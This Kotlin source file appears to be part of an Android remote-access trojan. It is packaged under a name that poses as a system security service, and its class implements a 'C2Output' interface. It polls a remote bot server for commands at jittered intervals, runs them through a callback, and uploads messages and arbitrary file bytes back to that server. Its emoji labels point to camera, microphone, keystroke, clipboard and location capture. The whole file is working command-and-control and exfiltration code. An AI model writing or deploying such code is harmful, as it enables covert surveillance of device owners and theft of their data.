package com.android.security.services.transport

import com.android.security.services.system.DiscordConfig
import com.android.security.services.system.DiscordEmbed
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import kotlin.random.Random
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class WhatsAppClient(
    private val botUrl: String = DiscordConfig.WHATSAPP_BOT_URL,
    private val deviceId: String = DiscordConfig.DEVICE_ID,
    private val apiKey: String = DiscordConfig.WHATSAPP_API_KEY
) : C2Output {

    private val client = OkHttpClient.Builder()
        .connectTimeout(10, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .writeTimeout(30, TimeUnit.SECONDS)
        .build()

    private val jsonMedia = "application/json".toMediaType()

    private fun requestBuilder(): Request.Builder = okhttp3.Request.Builder().apply {
        if (apiKey.isNotEmpty()) addHeader("Authorization", "Bearer $apiKey")
    }

    var onCommand: ((action: String, payload: String?) -> Unit)? = null

    @Volatile
    var connected: Boolean = false
        private set

    private var pollJob: Job? = null
    private var healthJob: Job? = null
    private var lastCommandId: String? = null

    fun start(scope: CoroutineScope) {
        pollJob = scope.launch {
            while (isActive) {
                try {
                    pollCommands()
                } catch (_: Exception) {}
                val jitter = (DiscordConfig.POLL_INTERVAL_MS * (0.7 + Random.nextDouble() * 0.6)).toLong().coerceAtLeast(2000L)
                delay(jitter)
            }
        }
        healthJob = scope.launch {
            while (isActive) {
                try {
                    val req = requestBuilder().url("$botUrl/health").get().build()
                    client.newCall(req).execute().use { resp ->
                        connected = resp.isSuccessful
                    }
                } catch (_: Exception) {
                    connected = false
                }
                delay((25000L + Random.nextLong(10001L)).coerceAtLeast(10000L))
            }
        }
    }

    fun stop() {
        pollJob?.cancel()
        pollJob = null
        healthJob?.cancel()
        healthJob = null
        connected = false
    }

    private suspend fun pollCommands() {
        val url = "$botUrl/api/poll?device=$deviceId${lastCommandId?.let { "&after=$it" } ?: ""}"
        val req = requestBuilder().url(url).get().build()
        client.newCall(req).execute().use { resp ->
            if (!resp.isSuccessful) return
            val body = resp.body?.string() ?: return
            val arr = org.json.JSONArray(body)
            if (arr.length() == 0) return
            var lastId: String? = null
            for (i in 0 until arr.length()) {
                val cmd = arr.getJSONObject(i)
                val id = cmd.getString("id")
                val action = cmd.optString("action", "")
                val payload = if (cmd.has("payload")) cmd.optString("payload", "") else null
                lastId = id
                try {
                    onCommand?.invoke(action, payload)
                } catch (_: Exception) {}
                ackCommand(id)
            }
            lastCommandId = lastId ?: lastCommandId
        }
    }

    private fun ackCommand(id: String) {
        try {
            val json = JSONObject().put("id", id)
            val req = requestBuilder()
                .url("$botUrl/api/ack")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override fun sendMsg(text: String) {
        try {
            val converted = convertEmojiShortcodes(text)
            val json = JSONObject().apply {
                put("device", deviceId)
                put("type", "text")
                put("content", converted)
            }
            val req = requestBuilder()
                .url("$botUrl/api/send")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override fun sendMsgAwait(text: String): String? {
        return try {
            val converted = convertEmojiShortcodes(text)
            val json = JSONObject().apply {
                put("device", deviceId)
                put("type", "text")
                put("content", converted)
            }
            val req = requestBuilder()
                .url("$botUrl/api/send")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().use { resp ->
                if (resp.isSuccessful) resp.body?.string() else null
            }
        } catch (_: Exception) { null }
    }

    override fun sendEmbed(content: String, embed: DiscordEmbed) {
        try {
            val json = JSONObject().apply {
                put("device", deviceId)
                put("type", "embed")
                put("content", convertEmojiShortcodes(content))
                put("embed", embed.toJson())
            }
            val req = requestBuilder()
                .url("$botUrl/api/send")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override fun sendFile(text: String, fileName: String, fileBytes: ByteArray) {
        try {
            val body = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("device", deviceId)
                .addFormDataPart("type", "file")
                .addFormDataPart("caption", text)
                .addFormDataPart("file", fileName, fileBytes.toRequestBody("application/octet-stream".toMediaType()))
                .build()
            val req = requestBuilder()
                .url("$botUrl/api/send")
                .post(body)
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override fun sendLargeOutput(prefix: String, content: String) {
        val maxLen = 4096
        val p = convertEmojiShortcodes(prefix)
        if (content.length <= maxLen) {
            sendMsg("$p$content")
        } else {
            val chunks = content.chunked(maxLen)
            sendMsg("$p (${chunks.size} parts)")
            chunks.forEachIndexed { i, chunk ->
                sendMsg("**Part ${i + 1}/${chunks.size}**\n$chunk")
            }
        }
    }

    override fun editMsg(messageId: String, newText: String) {
        try {
            val json = JSONObject().apply {
                put("device", deviceId)
                put("type", "edit")
                put("messageId", messageId)
                put("content", newText)
            }
            val req = requestBuilder()
                .url("$botUrl/api/send")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override fun editEmbed(messageId: String, content: String, embed: DiscordEmbed) {
        try {
            val json = JSONObject().apply {
                put("device", deviceId)
                put("type", "edit_embed")
                put("messageId", messageId)
                put("content", content)
                put("embed", embed.toJson())
            }
            val req = requestBuilder()
                .url("$botUrl/api/send")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override fun deleteMsg(messageId: String) {
        try {
            val json = JSONObject().apply {
                put("device", deviceId)
                put("type", "delete")
                put("messageId", messageId)
            }
            val req = requestBuilder()
                .url("$botUrl/api/delete")
                .post(json.toString().toRequestBody(jsonMedia))
                .build()
            client.newCall(req).execute().close()
        } catch (_: Exception) {}
    }

    override suspend fun sendFileAwait(text: String, fileName: String, fileBytes: ByteArray): String? {
        return try {
            val body = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("device", deviceId)
                .addFormDataPart("type", "file")
                .addFormDataPart("caption", text)
                .addFormDataPart("file", fileName, fileBytes.toRequestBody("application/octet-stream".toMediaType()))
                .build()
            val req = requestBuilder()
                .url("$botUrl/api/send")
                .post(body)
                .build()
            client.newCall(req).execute().use { resp ->
                if (resp.isSuccessful) resp.body?.string() else null
            }
        } catch (_: Exception) { null }
    }

    override fun isConnected(): Boolean = connected

    override fun getChannelId(): String = "whatsapp"

    override fun getUptime(): Long = 0L

    override fun getDeviceSuffix(): String = deviceId

    private fun convertEmojiShortcodes(text: String): String {
        val map = mapOf(
            ":white_check_mark:" to "✅", ":x:" to "❌", ":warning:" to "⚠️",
            ":rocket:" to "🚀", ":robot:" to "🤖", ":mag:" to "🔍",
            ":arrow_forward:" to "▶️", ":desktop:" to "🖥️", ":key:" to "🔑",
            ":signal_strength:" to "📶", ":syringe:" to "💉", ":book:" to "📖",
            ":arrow_down:" to "⬇️", ":package:" to "📦", ":wastebasket:" to "🗑️",
            ":arrows_counterclockwise:" to "🔄", ":skull:" to "💀",
            ":heartbeat:" to "💓", ":green_circle:" to "🟢", ":red_circle:" to "🔴",
            ":large_blue_circle:" to "🔵", ":satellite:" to "📡",
            ":shield:" to "🛡️", ":lock:" to "🔒", ":unlock:" to "🔓",
            ":camera:" to "📷", ":microphone:" to "🎤", ":round_pushpin:" to "📍",
            ":clipboard:" to "📋", ":keyboard:" to "⌨️", ":envelope:" to "📧",
            ":telephone_receiver:" to "📞", ":wifi:" to "📶", ":battery:" to "🔋",
            ":microscope:" to "🔬", ":bell:" to "🔔", ":terminal:" to "💻",
            ":house:" to "🏠", ":file_folder:" to "📁", ":evergreen_tree:" to "🌲",
            ":floppy_disk:" to "💾", ":arrow_up:" to "⬆️", ":arrow_right:" to "➡️",
            ":truck:" to "🚛", ":frame_photo:" to "🖼️", ":hand:" to "✋",
            ":vibration_mode:" to "📳", ":flashlight:" to "🔦",
            ":information_source:" to "ℹ️", ":bar_chart:" to "📊",
            ":globe_with_meridians:" to "🌐", ":clock1:" to "🕐",
            ":busts_in_silhouette:" to "👥", ":pick:" to "⛏️",
            ":scroll:" to "📜", ":stop_button:" to "⏹️", ":gear:" to "⚙️",
            ":phone:" to "📱", ":link:" to "🔗", ":black_large_square:" to "⬛",
            ":point_up:" to "☝️", ":eye:" to "👁️", ":bomb:" to "💣",
            ":fire:" to "🔥", ":droplet:" to "💧", ":zap:" to "⚡",
            ":star:" to "⭐", ":sparkles:" to "✨", ":question:" to "❓",
            ":exclamation:" to "❗", ":heavy_check_mark:" to "✔️",
            ":crown:" to "👑", ":gem:" to "💎", ":moneybag:" to "💰",
            ":chart_with_upwards_trend:" to "📈", ":memo:" to "📝",
            ":page_facing_up:" to "📄", ":inbox_tray:" to "📥",
            ":outbox_tray:" to "📤",
        )
        var result = text
        for ((code, emoji) in map) {
            result = result.replace(code, emoji)
        }
        return result
    }
}
